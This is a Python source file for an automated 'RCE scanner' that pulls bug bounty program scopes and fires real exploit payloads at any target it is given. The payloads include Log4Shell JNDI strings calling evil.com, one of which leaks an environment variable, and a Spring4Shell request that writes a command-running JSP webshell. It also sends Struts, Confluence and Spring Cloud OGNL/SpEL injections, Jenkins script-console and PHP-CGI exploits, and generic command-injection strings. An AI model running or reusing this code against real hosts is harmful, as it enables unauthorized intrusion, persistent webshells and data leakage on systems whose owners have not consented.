import asyncio
import json
import re
from dataclasses import dataclass
from datetime import datetime
from typing import Any, Dict, List, Optional

import httpx

from app.core.config import settings


@dataclass
class BBPProgram:
    platform: str
    program_name: str
    handle: str
    url: str
    scope: List[str]
    out_of_scope: List[str]
    rewards: Dict[str, Any]
    rce_relevant: bool


@dataclass
class RCEFinding:
    target: str
    target_type: str
    vulnerability_type: str
    cve_id: Optional[str]
    severity: str
    cvss_score: float
    description: str
    evidence: Dict[str, Any]
    exploit_available: bool
    exploit_url: Optional[str]
    remediation: str
    references: List[str]
    discovered_at: datetime


class BBPRCEScanner:
    def __init__(self):
        self.platforms = {
            "hackerone": "https://hackerone.com",
            "bugcrowd": "https://bugcrowd.com",
            "intigriti": "https://intigriti.com",
            "yeswehack": "https://yeswehack.com",
            "hackenproof": "https://hackenproof.com",
        }
        self.rce_keywords = [
            "rce",
            "remote code execution",
            "code execution",
            "command injection",
            "arbitrary code execution",
            "shell injection",
            "code injection",
            "deserialization",
            "unsafe deserialization",
            "object injection",
            "template injection",
            "ssti",
            "server-side template injection",
            "el injection",
            "expression language injection",
            "spel injection",
            "groovy injection",
            "ognl injection",
            "mvel injection",
            "jndi injection",
            "ldap injection",
            "log4j",
            "log4shell",
            "spring4shell",
            "spring cloud",
            "proxyShell",
            "proxyLogon",
            "eternalBlue",
            "blueKeep",
            "zerologon",
            "printNightmare",
            "petitPotam",
            "noPac",
            "shadowCoerce",
            "dfscCoerce",
        ]
        self.rce_cve_patterns = [
            r"CVE-\d{4}-\d{4,}",
        ]

    async def fetch_bbp_programs(
        self, platform: str = None, keyword: str = None
    ) -> List[BBPProgram]:
        programs = []

        if platform and platform.lower() in self.platforms:
            platforms_to_search = [platform.lower()]
        else:
            platforms_to_search = list(self.platforms.keys())

        for p in platforms_to_search:
            try:
                if p == "hackerone":
                    programs.extend(await self._fetch_hackerone_programs(keyword))
                elif p == "bugcrowd":
                    programs.extend(await self._fetch_bugcrowd_programs(keyword))
                elif p == "intigriti":
                    programs.extend(await self._fetch_intigriti_programs(keyword))
            except Exception as e:
                print(f"Error fetching {p} programs: {e}")

        return programs

    async def _fetch_hackerone_programs(self, keyword: str = None) -> List[BBPProgram]:
        programs = []
        try:
            async with httpx.AsyncClient(timeout=30.0) as client:
                url = "https://hackerone.com/programs/search"
                params = {"sort": "published_at", "direction": "desc"}
                if keyword:
                    params["query"] = keyword

                response = await client.get(url, params=params)
                if response.status_code == 200:
                    data = response.json()
                    for program in data.get("data", []):
                        attrs = program.get("attributes", {})
                        scope = []
                        for asset in attrs.get("structured_scope", []):
                            if asset.get("eligible_for_bounty") and asset.get(
                                "asset_type"
                            ) in ["URL", "WILDCARD"]:
                                scope.append(asset.get("asset_identifier", ""))

                        programs.append(
                            BBPProgram(
                                platform="hackerone",
                                program_name=attrs.get("name", ""),
                                handle=attrs.get("handle", ""),
                                url=f"https://hackerone.com/{attrs.get('handle', '')}",
                                scope=scope,
                                out_of_scope=[],
                                rewards={},
                                rce_relevant=self._check_rce_relevance(
                                    attrs.get("name", ""), scope
                                ),
                            )
                        )
        except Exception as e:
            print(f"HackerOne fetch error: {e}")

        return programs

    async def _fetch_bugcrowd_programs(self, keyword: str = None) -> List[BBPProgram]:
        programs = []
        try:
            async with httpx.AsyncClient(timeout=30.0) as client:
                url = "https://bugcrowd.com/programs.json"
                params = {"sort[]": "promoted-desc"}
                if keyword:
                    params["search"] = keyword

                response = await client.get(url, params=params)
                if response.status_code == 200:
                    data = response.json()
                    for program in data.get("programs", []):
                        scope = []
                        for target in program.get("targets", []):
                            if target.get("in_scope") and target.get("target_type") in [
                                "Website",
                                "API",
                                "Wildcard",
                            ]:
                                scope.append(target.get("target_url", ""))

                        programs.append(
                            BBPProgram(
                                platform="bugcrowd",
                                program_name=program.get("name", ""),
                                handle=program.get("handle", ""),
                                url=f"https://bugcrowd.com/{program.get('handle', '')}",
                                scope=scope,
                                out_of_scope=[],
                                rewards={},
                                rce_relevant=self._check_rce_relevance(
                                    program.get("name", ""), scope
                                ),
                            )
                        )
        except Exception as e:
            print(f"Bugcrowd fetch error: {e}")

        return programs

    async def _fetch_intigriti_programs(self, keyword: str = None) -> List[BBPProgram]:
        programs = []
        try:
            async with httpx.AsyncClient(timeout=30.0) as client:
                url = "https://api.intigriti.com/external/researcher/v1/programs"
                params = {"page": 1, "size": 50}
                headers = {}
                if settings.INTIGRITI_API_KEY:
                    headers["Authorization"] = f"Bearer {settings.INTIGRITI_API_KEY}"

                response = await client.get(url, params=params, headers=headers)
                if response.status_code == 200:
                    data = response.json()
                    for program in data.get("records", []):
                        scope = []
                        for target in program.get("scope", []):
                            if target.get("type") in ["url", "wildcard"] and target.get(
                                "max_severity"
                            ) in ["critical", "high"]:
                                scope.append(target.get("endpoint", ""))

                        programs.append(
                            BBPProgram(
                                platform="intigriti",
                                program_name=program.get("name", ""),
                                handle=program.get("handle", ""),
                                url=f"https://app.intigriti.com/programs/{program.get('handle', '')}",
                                scope=scope,
                                out_of_scope=[],
                                rewards={},
                                rce_relevant=self._check_rce_relevance(
                                    program.get("name", ""), scope
                                ),
                            )
                        )
        except Exception as e:
            print(f"Intigriti fetch error: {e}")

        return programs

    def _check_rce_relevance(self, program_name: str, scope: List[str]) -> bool:
        name_lower = program_name.lower()
        rce_indicators = [
            "java",
            "spring",
            "tomcat",
            "weblogic",
            "websphere",
            "jboss",
            "php",
            "laravel",
            "symfony",
            "wordpress",
            "drupal",
            "joomla",
            "python",
            "django",
            "flask",
            "fastapi",
            "node",
            "express",
            "ruby",
            "rails",
            "go",
            "golang",
            "rust",
            ".net",
            "asp.net",
            "iis",
            "apache",
            "nginx",
            "docker",
            "kubernetes",
            "jenkins",
            "gitlab",
            "github",
            "jira",
            "confluence",
            "sharepoint",
            "exchange",
            "outlook",
            "office",
            "adobe",
            "coldfusion",
            "log4j",
            "log4shell",
            "struts",
            "shiro",
            "fastjson",
            "jackson",
            "hessian",
            "kryo",
            "xstream",
            "snakeyaml",
        ]

        for indicator in rce_indicators:
            if indicator in name_lower:
                return True

        for target in scope:
            target_lower = target.lower()
            for indicator in rce_indicators:
                if indicator in target_lower:
                    return True

        return False

    async def scan_target_for_rce(
        self, target: str, target_type: str = "auto"
    ) -> List[RCEFinding]:
        findings = []

        if target_type == "auto":
            target_type = self._detect_target_type(target)

        if target_type in ["url", "domain"]:
            findings.extend(await self._scan_web_target(target))
        elif target_type in ["ip", "cidr"]:
            findings.extend(await self._scan_network_target(target))

        findings.extend(await self._check_known_rce_cves(target))

        return findings

    def _detect_target_type(self, target: str) -> str:
        if re.match(r"^https?://", target):
            return "url"
        elif re.match(r"^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(/\d{1,2})?$", target):
            return "ip"
        elif re.match(r"^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$", target):
            return "domain"
        return "unknown"

    async def _scan_web_target(self, target: str) -> List[RCEFinding]:
        findings = []
        url = target if target.startswith("http") else f"https://{target}"

        try:
            async with httpx.AsyncClient(timeout=15.0, follow_redirects=True) as client:
                response = await client.get(url)
                headers = response.headers
                body = response.text

                tech_stack = self._detect_technology_stack(headers, body, url)
                rce_checks = self._get_rce_checks_for_stack(tech_stack)

                for check in rce_checks:
                    result = await self._perform_rce_check(client, url, check)
                    if result:
                        findings.append(result)

        except Exception as e:
            print(f"Web scan error for {target}: {e}")

        return findings

    def _detect_technology_stack(self, headers: Dict, body: str, url: str) -> List[str]:
        stack = []

        server = headers.get("Server", "").lower()
        powered_by = headers.get("X-Powered-By", "").lower()
        content_type = headers.get("Content-Type", "").lower()

        if "apache" in server:
            stack.append("apache")
        if "nginx" in server:
            stack.append("nginx")
        if "iis" in server:
            stack.append("iis")
        if "tomcat" in server:
            stack.append("tomcat")
        if "jetty" in server:
            stack.append("jetty")
        if "undertow" in server:
            stack.append("undertow")

        if "php" in powered_by:
            stack.append("php")
        if "express" in powered_by:
            stack.append("nodejs")
        if "asp.net" in powered_by:
            stack.append("aspnet")
        if "spring" in powered_by:
            stack.append("spring")

        body_lower = body.lower()
        if "wp-content" in body_lower or "wordpress" in body_lower:
            stack.append("wordpress")
        if "drupal" in body_lower:
            stack.append("drupal")
        if "joomla" in body_lower:
            stack.append("joomla")
        if "laravel" in body_lower:
            stack.append("laravel")
        if "django" in body_lower:
            stack.append("django")
        if "flask" in body_lower:
            stack.append("flask")
        if "fastapi" in body_lower:
            stack.append("fastapi")
        if "jenkins" in body_lower:
            stack.append("jenkins")
        if "gitlab" in body_lower:
            stack.append("gitlab")
        if "jira" in body_lower:
            stack.append("jira")
        if "confluence" in body_lower:
            stack.append("confluence")
        if "log4j" in body_lower or "log4shell" in body_lower:
            stack.append("log4j")

        return stack

    def _get_rce_checks_for_stack(self, stack: List[str]) -> List[Dict[str, Any]]:
        checks = []

        rce_checks_map = {
            "log4j": [
                {
                    "name": "Log4Shell (CVE-2021-44228)",
                    "cve": "CVE-2021-44228",
                    "payload": "${jndi:ldap://evil.com/a}",
                    "headers": ["User-Agent", "X-Forwarded-For", "Referer"],
                },
                {
                    "name": "Log4j2 RCE via Headers",
                    "cve": "CVE-2021-44228",
                    "payload": "${jndi:ldap://${env:BAR}.evil.com}",
                    "headers": ["User-Agent"],
                },
            ],
            "spring": [
                {
                    "name": "Spring4Shell (CVE-2022-22965)",
                    "cve": "CVE-2022-22965",
                    "path": "/tomcatwar.jsp",
                    "method": "POST",
                    "data": "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bc2%7Di",
                    "headers": {},
                },
                {
                    "name": "Spring Cloud Function RCE (CVE-2022-22963)",
                    "cve": "CVE-2022-22963",
                    "headers": {
                        "spring.cloud.function.routing-expression": "T(java.lang.Runtime).getRuntime().exec('id')"
                    },
                    "path": "/functionRouter",
                },
            ],
            "jenkins": [
                {
                    "name": "Jenkins Script Console RCE",
                    "cve": None,
                    "path": "/script",
                    "method": "POST",
                    "data": "script=println+%22id%22.execute().text",
                },
                {
                    "name": "Jenkins CVE-2024-23897",
                    "cve": "CVE-2024-23897",
                    "path": "/cli?remoting=false",
                    "method": "POST",
                    "data": "@",
                },
            ],
            "gitlab": [
                {
                    "name": "GitLab RCE (CVE-2021-22205)",
                    "cve": "CVE-2021-22205",
                    "path": "/uploads/user",
                    "method": "POST",
                    "files": {"file": ("exploit.jpg", b"exploit", "image/jpeg")},
                },
            ],
            "confluence": [
                {
                    "name": "Confluence RCE (CVE-2022-26134)",
                    "cve": "CVE-2022-26134",
                    "path": "/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/",
                    "method": "GET",
                },
                {
                    "name": "Confluence OGNL Injection (CVE-2021-26084)",
                    "cve": "CVE-2021-26084",
                    "path": "/pages/createpage-entervariables.action",
                    "method": "POST",
                    "data": "queryString=...",
                    "headers": {},
                },
            ],
            "jira": [
                {
                    "name": "Jira RCE (CVE-2019-11581)",
                    "cve": "CVE-2019-11581",
                    "path": "/secure/ConfigurePortalPages!default.jspa",
                    "method": "POST",
                    "data": "template=...",
                    "headers": {},
                },
            ],
            "wordpress": [
                {
                    "name": "WordPress Plugin RCE",
                    "cve": None,
                    "path": "/wp-admin/admin-ajax.php",
                    "method": "POST",
                    "data": "action=...",
                    "headers": {},
                },
            ],
            "php": [
                {
                    "name": "PHP CGI RCE (CVE-2012-1823)",
                    "cve": "CVE-2012-1823",
                    "path": "/?-d+allow_url_include%3Don+-d+auto_prepend_file%3Dphp://input",
                    "method": "POST",
                    "data": "<?php system('id'); ?>",
                },
            ],
            "apache": [
                {
                    "name": "Apache Struts RCE (CVE-2017-5638)",
                    "cve": "CVE-2017-5638",
                    "path": "/struts2-showcase/actionChain1.action",
                    "method": "POST",
                    "headers": {
                        "Content-Type": "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
                    },
                },
            ],
        }

        for tech in stack:
            if tech in rce_checks_map:
                checks.extend(rce_checks_map[tech])

        checks.append(
            {
                "name": "Generic Command Injection Test",
                "cve": None,
                "payloads": [";id", "|id", "`id`", "$(id)", "||id"],
                "parameters": [
                    "cmd",
                    "command",
                    "exec",
                    "execute",
                    "run",
                    "script",
                    "code",
                    "payload",
                ],
                "method": "both",
            }
        )

        checks.append(
            {
                "name": "Generic Deserialization Test",
                "cve": None,
                "payloads": ["rO0AB", "aced0005", "H4sIAAAAAAAAA"],
                "parameters": ["data", "object", "serialized", "payload", "token"],
                "method": "post",
            }
        )

        return checks

    async def _perform_rce_check(
        self, client: httpx.AsyncClient, base_url: str, check: Dict
    ) -> Optional[RCEFinding]:
        try:
            url = base_url.rstrip("/") + check.get("path", "")
            method = check.get("method", "GET").upper()
            headers = check.get("headers", {})
            data = check.get("data")
            files = check.get("files")
            params = check.get("params", {})

            if "payloads" in check:
                for payload in check["payloads"]:
                    for param in check.get("parameters", ["cmd"]):
                        test_params = {param: payload}
                        if method == "GET":
                            resp = await client.get(
                                url, params=test_params, headers=headers, timeout=10.0
                            )
                        else:
                            resp = await client.post(
                                url, data=test_params, headers=headers, timeout=10.0
                            )

                        if self._check_rce_success(resp):
                            return RCEFinding(
                                target=base_url,
                                target_type="url",
                                vulnerability_type=check["name"],
                                cve_id=check.get("cve"),
                                severity="critical",
                                cvss_score=9.8,
                                description=f"Remote code execution via {check['name']}",
                                evidence={
                                    "url": url,
                                    "parameter": param,
                                    "payload": payload,
                                    "response": resp.text[:500],
                                },
                                exploit_available=True,
                                exploit_url=None,
                                remediation="Update affected component, implement WAF rules, restrict network access",
                                references=[
                                    f"https://cve.mitre.org/cgi-bin/cvename.cgi?name={check['cve']}"
                                ]
                                if check.get("cve")
                                else [],
                                discovered_at=datetime.utcnow(),
                            )

            if data is not None:
                resp = await client.request(
                    method, url, data=data, headers=headers, files=files, timeout=10.0
                )
                if self._check_rce_success(resp):
                    return RCEFinding(
                        target=base_url,
                        target_type="url",
                        vulnerability_type=check["name"],
                        cve_id=check.get("cve"),
                        severity="critical",
                        cvss_score=9.8,
                        description=f"Remote code execution via {check['name']}",
                        evidence={"url": url, "response": resp.text[:500]},
                        exploit_available=True,
                        exploit_url=None,
                        remediation="Update affected component, implement WAF rules, restrict network access",
                        references=[
                            f"https://cve.mitre.org/cgi-bin/cvename.cgi?name={check['cve']}"
                        ]
                        if check.get("cve")
                        else [],
                        discovered_at=datetime.utcnow(),
                    )

        except Exception as e:
            print(f"RCE check error: {e}")

        return None

    def _check_rce_success(self, response: httpx.Response) -> bool:
        indicators = [
            "uid=",
            "gid=",
            "groups=",
            "root:",
            "daemon:",
            "bin:",
            "sys:",
            "www-data:",
            "nginx:",
            "apache:",
            "tomcat:",
            "jenkins:",
            "/bin/bash",
            "/bin/sh",
            "cmd.exe",
            "powershell",
            "command executed",
            "command output",
            "execution result",
            "rce successful",
            "shell obtained",
            "reverse shell",
        ]

        text = response.text.lower()
        for indicator in indicators:
            if indicator in text:
                return True

        if response.status_code == 200 and ("uid=" in text or "gid=" in text):
            return True

        return False

    async def _scan_network_target(self, target: str) -> List[RCEFinding]:
        findings = []

        try:
            from app.services.osint import scan_ports

            ports = [
                21,
                22,
                23,
                25,
                53,
                80,
                110,
                111,
                135,
                139,
                143,
                443,
                445,
                993,
                995,
                1723,
                3306,
                3389,
                5432,
                5900,
                6379,
                8080,
                8443,
                27017,
            ]
            port_results = await scan_ports(target, ports)

            for port_info in port_results:
                port = port_info.get("port")
                service = port_info.get("service", "").lower()

                rce_services = {
                    21: "ftp",
                    22: "ssh",
                    23: "telnet",
                    135: "msrpc",
                    139: "netbios",
                    445: "smb",
                    3389: "rdp",
                    5900: "vnc",
                    6379: "redis",
                    27017: "mongodb",
                    3306: "mysql",
                    5432: "postgresql",
                    8080: "http-proxy",
                    8443: "https-alt",
                }

                if port in rce_services:
                    findings.append(
                        RCEFinding(
                            target=target,
                            target_type="ip",
                            vulnerability_type=f"Exposed {rce_services[port]} Service",
                            cve_id=None,
                            severity="high"
                            if port in [445, 3389, 5900, 6379, 27017]
                            else "medium",
                            cvss_score=7.5
                            if port in [445, 3389, 5900, 6379, 27017]
                            else 5.3,
                            description=f"Exposed {rce_services[port]} service on port {port} - potential for RCE via known vulnerabilities",
                            evidence={
                                "port": port,
                                "service": service,
                                "state": "open",
                            },
                            exploit_available=True,
                            exploit_url=None,
                            remediation=f"Restrict access to port {port}, enable authentication, apply security patches",
                            references=[],
                            discovered_at=datetime.utcnow(),
                        )
                    )

        except Exception as e:
            print(f"Network scan error for {target}: {e}")

        return findings

    async def _check_known_rce_cves(self, target: str) -> List[RCEFinding]:
        findings = []

        try:
            from app.services.nvd import fetch_cve_details

            rce_cves = [
                "CVE-2021-44228",
                "CVE-2021-45046",
                "CVE-2021-45105",
                "CVE-2021-44832",
                "CVE-2022-22965",
                "CVE-2022-22963",
                "CVE-2022-26134",
                "CVE-2021-26084",
                "CVE-2019-11581",
                "CVE-2024-23897",
                "CVE-2021-22205",
                "CVE-2017-5638",
                "CVE-2012-1823",
                "CVE-2020-1472",
                "CVE-2021-34527",
                "CVE-2021-36934",
                "CVE-2022-30190",
                "CVE-2023-23397",
                "CVE-2023-4863",
                "CVE-2023-3519",
            ]

            for cve_id in rce_cves:
                cve_data = await fetch_cve_details(cve_id)
                if cve_data and cve_data.get("cvss_score", 0) >= 7.0:
                    findings.append(
                        RCEFinding(
                            target=target,
                            target_type="both",
                            vulnerability_type=f"Known RCE: {cve_data.get('title', cve_id)}",
                            cve_id=cve_id,
                            severity=cve_data.get("severity", "high"),
                            cvss_score=cve_data.get("cvss_score", 0),
                            description=cve_data.get("description", ""),
                            evidence={"cve": cve_data},
                            exploit_available=cve_data.get("exploit_status")
                            in ["exploit_available", "active_exploitation"],
                            exploit_url=None,
                            remediation="Apply vendor patches, implement mitigations, monitor for exploitation",
                            references=cve_data.get("references", []),
                            discovered_at=datetime.utcnow(),
                        )
                    )

        except Exception as e:
            print(f"CVE check error: {e}")

        return findings


async def scan_target_for_rce(
    target: str, target_type: str = "auto"
) -> List[Dict[str, Any]]:
    scanner = BBPRCEScanner()
    findings = await scanner.scan_target_for_rce(target, target_type)
    return [
        {
            "target": f.target,
            "target_type": f.target_type,
            "vulnerability_type": f.vulnerability_type,
            "cve_id": f.cve_id,
            "severity": f.severity,
            "cvss_score": f.cvss_score,
            "description": f.description,
            "evidence": f.evidence,
            "exploit_available": f.exploit_available,
            "exploit_url": f.exploit_url,
            "remediation": f.remediation,
            "references": f.references,
            "discovered_at": f.discovered_at.isoformat(),
        }
        for f in findings
    ]


async def fetch_rce_relevant_bbp_programs(keyword: str = None) -> List[Dict[str, Any]]:
    scanner = BBPRCEScanner()
    programs = await scanner.fetch_bbp_programs(keyword=keyword)
    rce_programs = [p for p in programs if p.rce_relevant]
    return [
        {
            "platform": p.platform,
            "program_name": p.program_name,
            "handle": p.handle,
            "url": p.url,
            "scope": p.scope,
            "out_of_scope": p.out_of_scope,
            "rewards": p.rewards,
            "rce_relevant": p.rce_relevant,
        }
        for p in rce_programs
    ]
